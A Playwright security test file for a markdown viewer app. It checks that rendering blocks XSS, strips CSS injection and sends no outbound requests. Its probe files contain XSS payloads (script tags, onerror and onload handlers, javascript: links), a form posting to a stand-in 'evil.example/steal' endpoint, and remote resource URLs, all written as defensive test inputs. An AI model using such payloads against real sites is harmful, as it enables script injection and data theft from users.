/**
 * Responsibility: security boundary proofs (NFR-4, FR-8, MR-MAINT-01 R-01):
 *   - TC-SEC-01: XSS payloads blocked (scripts, event handlers, javascript: URLs, SVG/iframe)
 *   - TC-SEC-02: CSS injection (<style> tags and inline style="") stripped cleanly
 *   - TC-SEC-03: Zero outbound network requests across remote img, srcset, media, SVG, CSS @import, data:/blob:
 *   - file:// smoke: strict <meta> CSP allows offline file:// launch and same-folder blob: SVG rendering
 */
import { expect, test } from '@playwright/test';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';

import { openFolder, sampleDir } from './fixture.js';

const indexHtmlFileUrl = pathToFileURL(
  resolve(fileURLToPath(new URL('../index.html', import.meta.url))),
).href;

test.describe('Security boundary (TC-SEC-01..03 and file:// CSP)', () => {
  test('TC-SEC-01 — blocks XSS scripts, event handlers, javascript: links, SVG and iframes', async ({ page }) => {
    const dir = mkdtempSync(join(tmpdir(), 'md-sec-xss-'));
    const pageErrors: string[] = [];
    page.on('pageerror', (err) => pageErrors.push(err.message));

    try {
      writeFileSync(
        join(dir, 'xss.md'),
        [
          '# XSS Probe',
          '',
          '<script>window.__xss = 1;</script>',
          '<img src="x" onerror="window.__xss = 2">',
          '[Click me](javascript:window.__xss=3)',
          '<svg onload="window.__xss = 4"></svg>',
          '<iframe src="javascript:window.__xss=5"></iframe>',
          '<form action="https://evil.example/steal"><button formaction="https://evil.example/steal">Go</button></form>',
          '',
          'Safe paragraph text.',
        ].join('\n'),
        'utf8',
      );

      await openFolder(page, dir);
      await page.locator('.file-list__item', { hasText: 'xss.md' }).click();
      await expect(page.locator('#content h1')).toHaveText('XSS Probe');
      await expect(page.locator('#content')).toContainText('Safe paragraph text.');

      const xssFlag = await page.evaluate(() => (window as unknown as { __xss?: number }).__xss);
      expect(xssFlag).toBeUndefined();

      await expect(page.locator('#content script')).toHaveCount(0);
      await expect(page.locator('#content svg')).toHaveCount(0);
      await expect(page.locator('#content iframe')).toHaveCount(0);
      await expect(page.locator('#content form')).toHaveCount(0);
      await expect(page.locator('#content [onerror]')).toHaveCount(0);

      const jsLinks = await page.locator('#content a[href]').evaluateAll((els) =>
        els.map((el) => el.getAttribute('href') ?? '').filter((href) => /^\s*javascript:/i.test(href)),
      );
      expect(jsLinks).toEqual([]);
      expect(pageErrors).toEqual([]);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test('TC-SEC-02 — strips <style> tags and inline style attributes without hiding page chrome', async ({ page }) => {
    const dir = mkdtempSync(join(tmpdir(), 'md-sec-css-'));

    try {
      writeFileSync(
        join(dir, 'css.md'),
        [
          '# CSS Injection Probe',
          '',
          '<style>body { display: none !important; } .topbar, #file-list { display: none !important; }</style>',
          '<div style="position:fixed;inset:0;background:red">Fake overlay</div>',
          '<p style="color:red">Inline styled text</p>',
        ].join('\n'),
        'utf8',
      );

      await openFolder(page, dir);
      await page.locator('.file-list__item', { hasText: 'css.md' }).click();
      await expect(page.locator('#content h1')).toHaveText('CSS Injection Probe');

      await expect(page.locator('#content style')).toHaveCount(0);
      await expect(page.locator('#content [style]')).toHaveCount(0);
      await expect(page.locator('.topbar')).toBeVisible();
      await expect(page.locator('#file-list')).toBeVisible();
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test('TC-SEC-03 — triggers zero outbound requests and strips external/data/blob img src and srcset (D-MR-2)', async ({ page }) => {
    const dir = mkdtempSync(join(tmpdir(), 'md-sec-net-'));
    const outboundRequests: string[] = [];

    page.on('request', (req) => {
      const url = req.url();
      if (
        !url.startsWith('http://127.0.0.1:') &&
        !url.startsWith('http://localhost:') &&
        !url.startsWith('blob:') &&
        !url.startsWith('about:')
      ) {
        outboundRequests.push(url);
      }
    });

    try {
      writeFileSync(
        join(dir, 'network.md'),
        [
          '# Outbound Isolation Probe',
          '',
          '<img src="https://evil.example/a.png" alt="remote">',
          '<img srcset="https://evil.example/b.png 1x" alt="srcset">',
          '<img src="//evil.example/proto.png" alt="proto">',
          '<video poster="https://evil.example/c.png"><source src="https://evil.example/c.mp4"></video>',
          '<audio src="https://evil.example/d.mp3"></audio>',
          '<svg><image href="https://evil.example/e.svg"></image></svg>',
          '<style>@import url(https://evil.example/f.css);</style>',
          '<img src="data:image/svg+xml,<svg/>" alt="data-url">',
          '<img src="blob:https://evil.example/11111111-2222-3333-4444-555555555555" alt="raw-blob">',
        ].join('\n'),
        'utf8',
      );

      await openFolder(page, dir);
      await page.locator('.file-list__item', { hasText: 'network.md' }).click();
      await expect(page.locator('#content h1')).toHaveText('Outbound Isolation Probe');

      expect(outboundRequests).toEqual([]);
      await expect(page.locator('#content video, #content audio, #content source, #content svg, #content style')).toHaveCount(0);
      await expect(page.locator('#content [srcset]')).toHaveCount(0);

      const remainingImgSrcs = await page.locator('#content img').evaluateAll((imgs) =>
        imgs.map((img) => img.getAttribute('src')).filter((s) => s !== null),
      );
      expect(remainingImgSrcs).toEqual([]);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  test('file:// offline contract — strict meta CSP permits scripts, styles and same-folder blob: SVG with zero violations', async ({ page }) => {
    const pageErrors: string[] = [];
    page.on('pageerror', (err) => pageErrors.push(err.message));

    await page.addInitScript(() => {
      Object.defineProperty(window, 'showDirectoryPicker', { value: undefined, configurable: true });
      const violations: Array<{ directive: string; blockedURI: string }> = [];
      (window as unknown as { __cspViolations: typeof violations }).__cspViolations = violations;
      document.addEventListener('securitypolicyviolation', (e) => {
        violations.push({ directive: e.violatedDirective, blockedURI: e.blockedURI });
      });
    });

    await page.goto(indexHtmlFileUrl);
    await expect(page.locator('#choose-folder')).toBeVisible();

    const [chooser] = await Promise.all([
      page.waitForEvent('filechooser'),
      page.getByRole('button', { name: /choose folder/i }).click(),
    ]);
    await chooser.setFiles(sampleDir);

    await page.locator('.file-list__item', { hasText: 'guide.md' }).click();
    await expect(page.locator('#content h1')).toHaveText('Guide');

    const img = page.locator('#content img');
    await expect(img).toHaveAttribute('src', /^blob:/);
    await expect.poll(() =>
      img.evaluate((el) => {
        const image = el as HTMLImageElement;
        return image.complete && image.naturalWidth > 0;
      }),
    ).toBe(true);

    const cspViolations = await page.evaluate(
      () => (window as unknown as { __cspViolations: Array<{ directive: string; blockedURI: string }> }).__cspViolations,
    );
    expect(cspViolations).toEqual([]);
    expect(pageErrors).toEqual([]);
  });
});
